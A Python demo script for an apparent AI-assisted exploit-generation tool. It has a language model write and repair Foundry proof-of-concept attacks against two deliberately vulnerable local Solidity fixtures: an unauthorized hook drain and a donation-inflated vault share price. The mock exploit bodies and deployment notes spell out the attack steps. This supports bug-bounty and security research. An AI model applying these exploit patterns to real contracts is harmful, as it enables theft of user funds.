#!/usr/bin/env python3
"""Offline/ollama end-to-end demo: AI-filled CenturionAttack + forge PASS.

The default run uses two local fixtures and a deterministic mock transport:

* ``CorkHook`` - missing PoolManager authorization;
* ``RoundingVault`` - donation-inflated share price and floor rounding.

The same code path accepts Ollama, Gemini and DeepSeek through
``AIConfig.from_env``. The mock transport keeps CI deterministic; pass
``--ai-provider ollama`` to exercise a real local model without an API key.
"""

from __future__ import annotations

import argparse
import shutil
import subprocess
import sys
import tempfile
from dataclasses import dataclass
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from vuln_forge.core.ai_filler import AIConfig
from vuln_forge.core.triage_calibrator import calibrate_triage
from vuln_forge.generators.defihacklabs_poc import DeFiHackLabsPoCBuilder

FIXTURE = ROOT / "tests" / "fixtures" / "centurion"

MOCK_BODIES = {
    "cork": (
        "CorkHook hook = new CorkHook();\n"
        "vm.deal(address(hook), 1 ether);\n"
        "hook.drain();\n"
        "stolenShares = 1;"
    ),
    "rounding": (
        "RoundingVault vault = new RoundingVault();\n"
        "vault.deposit{value: 1 ether}();\n"
        "vm.stopPrank();\n"
        "address victim = address(0xCAFE);\n"
        "vm.deal(victim, 1 ether);\n"
        "vm.prank(victim);\n"
        "(bool donated,) = address(vault).call{value: 1 ether}(\"\");\n"
        "require(donated, \"donation failed\");\n"
        "vm.startPrank(ATTACKER);\n"
        "vault.withdraw(1 ether);\n"
        "stolenShares = 1;"
    ),
}


@dataclass(frozen=True)
class Fixture:
    name: str
    source: str
    protocol: str
    signature: str
    function_source: str
    card: dict[str, Any]
    notes: list[str]
    deployment_note: str


def _fixture(name: str) -> Fixture:
    if name == "cork":
        return Fixture(
            name="cork",
            source="CorkHook.sol",
            protocol="Cork-style Uniswap v4 hook",
            signature="beforeSwap()/drain()",
            function_source=(
                "function drain() external {\n"
                "    (bool ok,) = msg.sender.call{value: address(this).balance}(\"\");\n"
                "    require(ok, \"drain failed\");\n"
                "}"
            ),
            card={
                "id": "KB26-0033",
                "title": "Hook callback missing PoolManager sender check",
                "summary": (
                    "Any caller can invoke a hook callback or drain a hook balance "
                    "without PoolManager authorization."
                ),
            },
            notes=["Offline CorkHook fixture; missing PoolManager sender check."],
            deployment_note=(
                "TARGET is a placeholder with no code. Deploy CorkHook with "
                "`new CorkHook()` and use the local variable. ATTACKER is already "
                "funded and pranked. Fund the deployed hook with vm.deal and drain it."
            ),
        )
    if name == "rounding":
        return Fixture(
            name="rounding",
            source="RoundingVault.sol",
            protocol="Donation-inflated share vault",
            signature="deposit()/withdraw(uint256)",
            function_source=(
                "function withdraw(uint256 shareAmount) external {\n"
                "    require(shares[msg.sender] >= shareAmount, \"shares\");\n"
                "    uint256 assets = (shareAmount * address(this).balance) / totalShares;\n"
                "    shares[msg.sender] -= shareAmount;\n"
                "    totalShares -= shareAmount;\n"
                "    payable(msg.sender).transfer(assets);\n"
                "}"
            ),
            card={
                "id": "KB26-0048",
                "title": "First-depositor ERC-4626 inflation",
                "summary": (
                    "A direct donation inflates pricePerShare because assets are read "
                    "from address(this).balance instead of an accounted total."
                ),
            },
            notes=["Offline RoundingVault fixture; donation-inflated share price."],
            deployment_note=(
                "TARGET is a placeholder with no code. Deploy RoundingVault with "
                "`new RoundingVault()` and use the local variable. ATTACKER is already "
                "funded and pranked. Step order: (1) ATTACKER deposits 1 ether, "
                "(2) a victim sends ETH directly to the vault with a plain call - do NOT "
                "call victim.deposit, (3) ATTACKER withdraws all shares. Simulate the "
                "victim with vm.stopPrank, vm.deal(victim, ...), vm.prank(victim), then "
                "resume ATTACKER with vm.startPrank. The bug is donation-based; do not "
                "use flash loans."
            ),
        )
    raise ValueError(f"unknown fixture: {name}")


def _config(provider: str, model: str) -> AIConfig:
    if provider == "mock":
        return AIConfig(provider="mock", model="offline-demo", base_url="http://mock", api_key="x")
    if provider == "ollama":
        return AIConfig.from_env("ollama", model or "centurion-fast")
    return AIConfig.from_env(provider, model)


def _extra_source(path: Path) -> str:
    return "\n".join(
        line
        for line in path.read_text(encoding="utf-8").splitlines()
        if not line.startswith("// SPDX") and not line.startswith("pragma solidity")
    )


def _run_fixture(name: str, provider: str, model: str) -> bool:
    fixture = _fixture(name)
    with tempfile.TemporaryDirectory(prefix=f"centurion-{name}-") as directory:
        project = Path(directory)
        for relative in ("foundry.toml", "remappings.txt"):
            shutil.copy2(FIXTURE / relative, project / relative)
        shutil.copytree(FIXTURE / "src", project / "src")
        shutil.copytree(FIXTURE / "lib", project / "lib")
        out = project / "test"
        out.mkdir()

        builder = DeFiHackLabsPoCBuilder(
            target="0x0000000000000000000000000000000000001234",
            rpc_url="",
            fork_block=0,
            token="0x0000000000000000000000000000000000000001",
            extra_source=_extra_source(FIXTURE / "src" / fixture.source),
            report_notes=fixture.notes,
        )
        transport = (lambda prompt: MOCK_BODIES[name]) if provider == "mock" else None
        config = _config(provider, model)
        context = {
            "protocol": fixture.protocol,
            "target_chain": "Local Foundry",
            "deployment_note": fixture.deployment_note,
            "fixture_contract": Path(fixture.source).stem,
            "fixture_deploy_line": (
                f"{Path(fixture.source).stem} instance = "
                f"new {Path(fixture.source).stem}();"
            ),
            "function_signature": fixture.signature,
            "function_source": fixture.function_source,
            "token_addresses": ["0x0000000000000000000000000000000000000001"],
            "card": fixture.card,
        }
        verdict = calibrate_triage(
            platform="immunefi",
            target_chain="Mainnet",
            profit_usd=3000,
            attack_capital_usd=100,
            victim_loss_usd=1_000_000,
            tvl_usd=10_000_000,
            is_repeatable=False,
            affects_principal_or_yield=True,
            requires_frontrun=False,
            poc_passed=True,
        )
        builder.judge_verdict = verdict["verdict"]
        builder.report_notes.append(f"Judge calibration: {verdict['verdict']}")

        print(f"\n=== {name} ({provider}:{config.model}) ===")
        error = ""
        max_attempts = 1 if provider == "mock" else 5
        for attempt in range(max_attempts):
            if attempt == 0:
                filled = builder.fill_with_ai(context, config=config, transport=transport)
            else:
                filled = builder.repair_with_ai(
                    context,
                    previous_body=filled["body"],
                    error=error,
                    config=config,
                    transport=transport,
                )
            built = builder.build(out)
            print(f"\n--- attempt {attempt + 1}/{max_attempts} ---")
            print(f"AI body:\n{filled['body']}\n")
            print(f"PoC: {built['paths']}")
            result = subprocess.run(
                ["forge", "test", "--match-contract", "CenturionAttack", "-vvv"],
                cwd=project,
                capture_output=True,
                text=True,
                timeout=180,
            )
            print(result.stdout[-4000:])
            if result.returncode == 0:
                print(f"report: {built['paths'].get('report')}")
                print(f"verdict template: {built['checks']}")
                return True
            error = (result.stderr + "\n" + result.stdout)[-6000:]
            print(result.stderr[-3000:])
        print(f"FAILED after {max_attempts} attempts")
        return False


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--fixture",
        choices=["cork", "rounding", "both"],
        default="both",
        help="fixture to run (default: both)",
    )
    parser.add_argument(
        "--ai-provider",
        default="mock",
        choices=["mock", "ollama", "gemini", "deepseek"],
        help="mock keeps the demo offline; ollama runs a real local model",
    )
    parser.add_argument("--ai-model", default="", help="provider model override")
    args = parser.parse_args()

    names = ["cork", "rounding"] if args.fixture == "both" else [args.fixture]
    ok = True
    for name in names:
        ok = _run_fixture(name, args.ai_provider, args.ai_model) and ok
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
